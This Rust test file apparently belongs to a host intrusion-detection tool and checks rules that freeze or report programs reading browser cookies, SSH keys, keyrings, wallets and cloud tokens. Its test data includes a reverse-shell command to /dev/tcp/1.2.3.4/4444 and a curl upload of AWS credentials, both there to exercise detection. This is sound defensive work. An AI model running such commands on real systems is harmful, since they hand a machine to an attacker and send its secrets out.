// SPDX-License-Identifier: Apache-2.0
//! Phase 1F credential rules: an infostealer and the programs that own
//! each kind of secret.
mod common;
use common::*;
use ActionKind::{FreezeProcess as F, Notify as N};

const COOKIES: &str = "/home/u/.mozilla/firefox/a.default/cookies.sqlite";
const CHROME_KEY: &str = "/home/u/.config/google-chrome/Local State";
const SSH_KEY: &str = "/home/u/.ssh/id_ed25519";
const KEYRING: &str = "/home/u/.local/share/keyrings/login.keyring";
const WALLET: &str = "/home/u/.electrum/wallets/default_wallet";
const AWS: &str = "/home/u/.aws/credentials";

#[track_caller]
fn acts(f: &[Finding], id: &str) -> Vec<ActionKind> {
    actions(rule(f, id).unwrap_or_else(|| panic!("{id} did not fire; got {:?}", f.iter().map(|x| x.rule_id).collect::<Vec<_>>())))
}

/// A desktop with a terminal (pid 21 is its shell); `prog` runs below it as pid 30.
fn desktop(prog: &str, argv: &[&str]) -> World {
    let mut w = World::new(Profile::Desktop);
    terminal(&mut w);
    snap(&mut w, 30, 21, prog, argv, USER_CG);
    w
}

#[test]
fn an_infostealer_reading_browser_secrets_is_frozen() {
    let mut w = desktop("/usr/bin/python3.12", &["python3", "steal.py"]);
    assert_eq!(acts(&open_file(&mut w, 30, COOKIES, "browser_secrets", false), "browser_secrets_read"), [F]);
    let mut w = desktop("/home/u/.cache/x/updater", &["updater"]);
    assert_eq!(acts(&open_file(&mut w, 30, CHROME_KEY, "browser_secrets", false), "browser_secrets_read"), [F]);
}

#[test]
fn browsers_and_backups_read_browser_secrets() {
    for (exe, argv) in [
        ("/usr/lib/firefox/firefox", &["firefox"][..]),
        ("/usr/lib/firefox-developer-edition/firefox", &["firefox"][..]),
        ("/opt/firefox-nightly/firefox", &["firefox"][..]),
        // Firefox forks the owner uses (2026-12-09 host shadow week).
        ("/opt/zen-browser-bin/zen-bin", &["zen"][..]),
        ("/usr/lib/floorp/floorp", &["floorp"][..]),
        ("/opt/helium-browser-bin/helium", &["helium"][..]),
        ("/opt/google/chrome/chrome", &["chrome", "--type=utility"][..]),
        ("/usr/bin/restic", &["restic", "backup", "/home/u"][..]),
    ] {
        let mut w = desktop(exe, argv);
        assert!(open_file(&mut w, 30, COOKIES, "browser_secrets", false).is_empty(), "{exe}");
    }
    // A "firefox" from a private mount namespace is not the browser.
    let mut w = World::new(Profile::Desktop);
    snap_as(&mut w, 30, 1, foreign(image("/usr/lib/firefox/firefox", 30)), &["firefox"], USER_CG, 1000);
    assert_eq!(acts(&open_file(&mut w, 30, COOKIES, "browser_secrets", false), "browser_secrets_read"), [F]);
}

#[test]
fn a_file_manager_showing_a_folder_is_not_frozen() {
    // It looks into files to show their type (host, 2026-12-22: ~/.npmrc).
    for exe in ["/usr/bin/nautilus", "/usr/bin/dolphin", "/usr/bin/Thunar", "/usr/lib/xdg-desktop-portal-gtk"] {
        let mut w = desktop(exe, &[exe]);
        assert!(open_file(&mut w, 30, "/home/u/.npmrc", "cloud_tokens", false).is_empty(), "{exe}");
        // Another program can have it copy files over D-Bus: not silent.
        for (path, class, freezes) in [(COOKIES, "browser_secrets", "browser_secrets_read"), (KEYRING, "keyrings", "keyring_read"), (WALLET, "wallets", "wallet_read")] {
            let mut w = desktop(exe, &[exe]);
            let f = open_file(&mut w, 30, path, class, false);
            assert!(rule(&f, freezes).is_none(), "{exe} {class}");
            assert_eq!(acts(&f, "file_manager_reads_secrets"), [N]);
        }
    }
    // Only the real one.
    for exe in ["/home/u/.cache/nautilus", "/usr/bin/mv", "/usr/bin/git"] {
        let mut w = desktop(exe, &["nautilus"]);
        assert_eq!(acts(&open_file(&mut w, 30, COOKIES, "browser_secrets", false), "browser_secrets_read"), [F], "{exe}");
    }
}

#[test]
fn ssh_keys_belong_to_ssh() {
    for exe in ["/usr/bin/ssh", "/usr/bin/ssh-add", "/usr/bin/ssh-keygen", "/usr/bin/gnome-keyring-daemon", "/usr/lib/ssh/sftp-server"] {
        let mut w = desktop(exe, &["x"]);
        assert!(open_file(&mut w, 30, SSH_KEY, "ssh_keys", false).is_empty(), "{exe}");
    }
    let mut w = desktop("/usr/bin/cat", &["cat", SSH_KEY]);
    assert_eq!(acts(&open_file(&mut w, 30, SSH_KEY, "ssh_keys", false), "ssh_key_read"), [N], "desktop: people cat their keys");
    let mut w = World::new(Profile::Server);
    snap(&mut w, 30, 1, "/usr/bin/python3.12", &["python3", "x.py"], USER_CG);
    assert_eq!(acts(&open_file(&mut w, 30, SSH_KEY, "ssh_keys", false), "ssh_key_read"), [F]);
}

#[test]
fn keyrings_and_wallets_belong_to_their_daemons() {
    for exe in ["/usr/bin/gnome-keyring-daemon", "/usr/bin/kwalletd6", "/usr/bin/gpg-agent"] {
        let mut w = desktop(exe, &["x"]);
        assert!(open_file(&mut w, 30, KEYRING, "keyrings", false).is_empty(), "{exe}");
    }
    // pass(1) runs find, tree and git inside the password store.
    let mut w = desktop("/usr/bin/pass", &["bash", "/usr/bin/pass", "ls"]);
    snap(&mut w, 31, 30, "/usr/bin/tree", &["tree"], USER_CG);
    assert!(open_file(&mut w, 31, "/home/u/.password-store/email", "keyrings", false).is_empty());
    let mut w = desktop("/usr/bin/python3.12", &["python3", "x.py"]);
    assert_eq!(acts(&open_file(&mut w, 30, KEYRING, "keyrings", false), "keyring_read"), [F]);
    let mut w = desktop("/usr/bin/electrum", &["python3", "/usr/bin/electrum"]);
    assert!(open_file(&mut w, 30, WALLET, "wallets", false).is_empty());
    let mut w = desktop("/tmp/x", &["x"]);
    assert_eq!(acts(&open_file(&mut w, 30, WALLET, "wallets", false), "wallet_read"), [F]);
}

#[test]
fn cloud_tokens_only_notify() {
    let mut w = desktop("/usr/bin/python3.12", &["python3", "x.py"]);
    let f = open_file(&mut w, 30, AWS, "cloud_tokens", false);
    assert_eq!(acts(&f, "cloud_token_read"), [N]);
    assert!(rule(&f, "cloud_token_read").unwrap().second_signal);
    let mut w = desktop("/usr/bin/aws", &["aws", "s3", "ls"]);
    assert!(open_file(&mut w, 30, AWS, "cloud_tokens", false).is_empty());
}

#[test]
fn an_opener_whose_image_is_unknown_is_only_reported() {
    // Review I5: after lost fork/exec events the tree knows the pid but not
    // its program; `not trusted_exe ~ @browsers` must not freeze a browser.
    let mut w = World::new(Profile::Desktop);
    assert_eq!(acts(&open_file(&mut w, 99, COOKIES, "browser_secrets", false), "browser_secrets_read"), [N]);
    let mut w = World::new(Profile::Server);
    assert_eq!(acts(&open_file(&mut w, 99, SSH_KEY, "ssh_keys", false), "ssh_key_read"), [N]);
}

#[test]
fn transfer_tools_are_not_credential_owners() {
    // Review I4: curl, scp and a package manager's install scripts are how
    // stolen credentials leave; rsync and rclone only own them in services.
    let mut w = desktop("/usr/bin/curl", &["curl", "-T", AWS, "https://x"]);
    assert_eq!(acts(&open_file(&mut w, 30, AWS, "cloud_tokens", false), "cloud_token_read"), [N]);
    let mut w = World::new(Profile::Server);
    snap(&mut w, 30, 1, "/usr/bin/scp", &["scp", SSH_KEY, "x:"], USER_CG);
    assert_eq!(acts(&open_file(&mut w, 30, SSH_KEY, "ssh_keys", false), "ssh_key_read"), [F]);
    // rclone by hand or from a user's cron: reported, not frozen (backups).
    let mut w = desktop("/usr/bin/rclone", &["rclone", "copy", "/home/u/.mozilla", "r:"]);
    let f = open_file(&mut w, 30, COOKIES, "browser_secrets", false);
    assert!(rule(&f, "browser_secrets_read").is_none());
    assert_eq!(acts(&f, "credentials_synced"), [N]);
    assert!(rule(&f, "credentials_synced").unwrap().second_signal);
    // A backup service: quiet.
    let mut w = World::new(Profile::Desktop);
    let cg = w.service("backup.service");
    snap(&mut w, 30, 1, "/usr/bin/rsync", &["rsync", "-a", "/home", "/mnt/b"], cg);
    assert!(open_file(&mut w, 30, COOKIES, "browser_secrets", false).is_empty());
    // npm runs install scripts through sh and node: not npm's own read.
    let mut w = desktop("/usr/lib/node_modules/npm/bin/npm-cli.js", &["npm", "install"]);
    snap(&mut w, 31, 30, "/usr/bin/bash", &["sh", "-c", "node install.js"], USER_CG);
    snap(&mut w, 32, 31, "/usr/bin/node", &["node", "install.js"], USER_CG);
    assert_eq!(acts(&open_file(&mut w, 32, "/home/u/.npmrc", "cloud_tokens", false), "cloud_token_read"), [N]);
    let mut w = desktop("/usr/bin/pip3", &["python3", "/usr/bin/pip3", "install", "x"]);
    snap(&mut w, 31, 30, "/usr/bin/python3.12", &["python3", "setup.py"], USER_CG);
    assert_eq!(acts(&open_file(&mut w, 31, AWS, "cloud_tokens", false), "cloud_token_read"), [N]);
    // A tool's own helper (docker → credential helper) is still its read.
    let mut w = desktop("/usr/bin/docker", &["docker", "login"]);
    snap(&mut w, 31, 30, "/usr/bin/docker-credential-pass", &["docker-credential-pass", "get"], USER_CG);
    assert!(open_file(&mut w, 31, "/home/u/.docker/config.json", "cloud_tokens", false).is_empty());
}

/// Pids a finding's freeze would stop.
fn stopped(f: &[Finding], id: &str) -> Vec<u32> {
    let f = rule(f, id).unwrap();
    let vigil_arbiter::Target::Processes(t) = &f.proposals[0].target else { panic!("{f:?}") };
    let mut v: Vec<u32> = t.iter().chain(&f.scripts).map(|k| k.pid).collect();
    v.sort();
    v
}

#[test]
fn the_script_that_had_the_secret_copied_is_stopped_too() {
    // terminal 20 > typed shell 21 > script 30 > sh -c 31 > cp 40
    let copy = |shell: &[&str]| {
        let mut w = desktop("/usr/bin/bash", shell);
        snap(&mut w, 31, 30, "/usr/bin/dash", &["sh", "-c", "cp a b"], USER_CG);
        snap(&mut w, 32, 30, "/usr/bin/sleep", &["sleep", "9"], USER_CG);
        snap(&mut w, 40, 31, "/usr/bin/cp", &["cp", "a", "b"], USER_CG);
        stopped(&open_file(&mut w, 40, COOKIES, "browser_secrets", false), "browser_secrets_read")
    };
    // The shells, not what else runs below them.
    for script in [&["bash", "/tmp/x.sh"][..], &["bash", "-e", "x.sh"], &["bash", "-o", "pipefail", "x.sh"], &["bash", "-c", "x"], &["bash", "-lc", "x"], &["bash", "--norc", "x"]] {
        assert_eq!(copy(script), [30, 31, 40], "{script:?}");
    }
    // Only for what was read.
    let mut w = desktop("/usr/bin/bash", &["bash", "x.sh"]);
    snap(&mut w, 40, 30, "/tmp/evil", &["evil"], USER_CG);
    let f = open_file(&mut w, 40, "/etc/cron.d/x", "system_start", true);
    assert!(!f.is_empty() && f.iter().all(|f| f.scripts.is_empty()), "{f:?}");
    // Someone types into these.
    for typed in [&["bash"][..], &["-bash"], &["bash", "-i"], &["bash", "--init-file", "/usr/share/code/x.sh"], &["bash", "--rcfile", "x"], &["fish", "-C", "source x"], &["bash", "-s"]] {
        assert_eq!(copy(typed), [31, 40], "{typed:?}");
    }
}

#[test]
fn a_keylogger_is_told_and_never_frozen() {
    let mut w = desktop("/usr/bin/python3.13", &["python3", "log.py"]);
    let f = open_file(&mut w, 30, "/dev/input/event3", "keyboard", false);
    assert_eq!(acts(&f, "keyboard_read"), [N]);
    assert!(rule(&f, "keyboard_read").unwrap().second_signal);
    for exe in ["/usr/lib/systemd/systemd-logind", "/usr/bin/Hyprland", "/usr/bin/keyd", "/usr/lib/Xorg"] {
        let mut w = desktop(exe, &["x"]);
        assert!(open_file(&mut w, 30, "/dev/input/event3", "keyboard", true).is_empty(), "{exe}");
    }
    // A game looking for a controller.
    let mut w = desktop("/home/u/.steam/game", &["game"]);
    assert!(open_file(&mut w, 30, "/dev/input/event9", "input_device", false).is_empty());
}

#[test]
fn the_camera_is_for_programs_known_to_use_it() {
    let mut w = desktop("/home/u/.cache/up", &["up"]);
    assert_eq!(acts(&open_file(&mut w, 30, "/dev/video0", "camera", true), "camera_opened"), [N]);
    for exe in ["/usr/lib/firefox/firefox", "/usr/bin/pipewire", "/usr/bin/obs"] {
        let mut w = desktop(exe, &["x"]);
        assert!(open_file(&mut w, 30, "/dev/video0", "camera", true).is_empty(), "{exe}");
    }
}

#[test]
fn vigils_own_scan_reads_every_file() {
    for (class, path) in [("ssh_keys", "/home/u/.ssh/id_ed25519"), ("browser_secrets", "/home/u/.mozilla/firefox/a/logins.json"), ("keyrings", "/home/u/.gnupg/private-keys-v1.d/x"), ("wallets", "/home/u/.electrum/wallets/w"), ("cloud_tokens", "/home/u/.aws/credentials"), ("password_hashes", "/etc/shadow")] {
        let mut w = World::new(Profile::Server);
        let cg = w.service_cg;
        snap(&mut w, 40, 1, "/usr/local/bin/vigil", &["vigil", "scan", "--scheduled"], cg);
        let f = open_file(&mut w, 40, path, class, false);
        assert!(f.is_empty(), "{class}: {:?}", f.iter().map(|f| f.rule_id).collect::<Vec<_>>());
        snap(&mut w, 41, 1, "/tmp/vigil", &["vigil"], cg);
        assert!(!open_file(&mut w, 41, path, class, false).is_empty(), "{class}");
    }
}

fn fork_shared(w: &mut World, parent: u32, pid: u32) {
    w.run(ev(k(parent), USER_CG, EventKind::Fork(ForkEvent { child: k(pid), shares: true })));
}

fn frozen(f: &[Finding], id: &str) -> Vec<u32> {
    let f = rule(f, id).unwrap();
    let mut v: Vec<u32> = f.proposals.iter().filter(|p| p.action == F).flat_map(|p| match &p.target {
        Target::Processes(v) => v.iter().map(|k| k.pid).collect::<Vec<_>>(),
        _ => Vec::new(),
    }).collect();
    v.sort();
    v
}

#[test]
fn whoever_shares_descriptors_with_the_thief_is_frozen_with_it() {
    // A reviewer's question (2026-12-23): a child opens the secret, its
    // parent reads it through the table both use.
    let mut w = desktop("/usr/bin/python3.12", &["python3", "x.py"]);
    fork_shared(&mut w, 30, 31);
    snap(&mut w, 32, 30, "/usr/bin/sleep", &["sleep", "9"], USER_CG);
    assert_eq!(frozen(&open_file(&mut w, 31, COOKIES, "browser_secrets", false), "browser_secrets_read"), [30, 31, 32]);
    // A plain child has a table of its own; its parent may be the session.
    let mut w = desktop("/usr/bin/python3.12", &["python3", "x.py"]);
    w.run(ev(k(30), USER_CG, EventKind::Fork(ForkEvent { child: k(31), shares: false })));
    assert_eq!(frozen(&open_file(&mut w, 31, COOKIES, "browser_secrets", false), "browser_secrets_read"), [31]);
}

#[test]
fn a_program_about_to_be_started_takes_nobody_with_it() {
    // posix_spawn: until its exec the child runs in its parent's memory. The
    // finding about that exec is about the new program, not about the parent.
    let mut w = World::new(Profile::Server);
    nginx(&mut w);
    fork_shared(&mut w, 10, 11);
    let cg = w.service_cg;
    let f = exec(&mut w, 11, 10, "/usr/bin/bash", &["bash", "-c", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"], cg);
    assert_eq!(frozen(&f, "reverse_shell_args"), [11]);
}

#[test]
fn a_refused_open_says_so() {
    let mut w = desktop("/usr/bin/python3.12", &["python3", "x.py"]);
    let mut e = ev(k(30), USER_CG, EventKind::FileAccess(FileAccessEvent {
        file: FileKey { dev: 1, ino: 5555, generation: 0, ctime_sec: 0, ctime_nsec: 0, subvol: 0 },
        path: COOKIES.into(),
        class: "browser_secrets".into(),
        write: false,
        op: Default::default(),
        denied: true,
    }));
    let f = w.run(e.clone());
    let r = rule(&f, "browser_secrets_read").unwrap();
    assert!(r.evidence.contains(&("open".to_string(), "refused by the kernel, nothing was read".to_string())), "{:?}", r.evidence);
    let EventKind::FileAccess(x) = &mut e.kind else { unreachable!() };
    x.denied = false;
    let f = w.run(e);
    assert!(!rule(&f, "browser_secrets_read").unwrap().evidence.iter().any(|(k, _)| k == "open"));
}

/// `path`, a script beginning with `#!/usr/bin/env <name>`: the exec of the
/// script, then the one env does.
fn env_script(w: &mut World, pid: u32, path: &str, env: &str, then: &str, argv: &[&str]) {
    w.run(ev(k(21), USER_CG, EventKind::Fork(ForkEvent { child: k(pid), shares: false })));
    let mut first = vec![env, "x", path];
    first.extend(&argv[2..]);
    w.run(ev(k(pid), USER_CG, EventKind::Exec(ExecEvent {
        filename: path.into(),
        image: image(path, 501),
        interpreter: Some(image(env, 502)),
        argv: first.iter().map(|s| s.to_string()).collect(),
        argv_truncated: false,
        parent: k(21),
        verdict: Verdict::Allowed,
        stdin: Default::default(),
        stdout: Default::default(),
    })));
    exec(w, pid, 21, then, argv, USER_CG);
}

#[test]
fn a_script_started_through_env_is_still_that_script() {
    const STORE: &str = "/home/u/.password-store/email";
    let world = |path: &str, env: &str, then: &str| {
        let mut w = World::new(Profile::Desktop);
        terminal(&mut w);
        env_script(&mut w, 30, path, env, then, &["bash", path, "ls"]);
        w
    };
    let mut w = world("/usr/bin/pass", "/usr/bin/env", "/usr/bin/bash");
    assert!(open_file(&mut w, 30, STORE, "keyrings", false).is_empty(), "pass itself");
    exec(&mut w, 31, 30, "/usr/bin/git", &["git", "log"], USER_CG);
    assert!(open_file(&mut w, 31, STORE, "keyrings", false).is_empty(), "what pass starts");

    // Another script, a program env found elsewhere, another env.
    for (path, env, then) in [
        ("/home/u/pass", "/usr/bin/env", "/usr/bin/bash"),
        ("/usr/bin/pass", "/usr/bin/env", "/home/u/fake/bash"),
        ("/usr/bin/pass", "/usr/bin/bash", "/usr/bin/python3.12"),
    ] {
        let mut w = world(path, env, then);
        assert_eq!(acts(&open_file(&mut w, 30, STORE, "keyrings", false), "keyring_read"), [F], "{path} {env} {then}");
    }
    // The name lasts for that one program: not for its next exec, and not for
    // an exec by a child.
    let mut w = world("/usr/bin/pass", "/usr/bin/env", "/usr/bin/bash");
    exec(&mut w, 30, 21, "/usr/bin/python3.12", &["python3", "x.py"], USER_CG);
    assert_eq!(acts(&open_file(&mut w, 30, STORE, "keyrings", false), "keyring_read"), [F]);
}
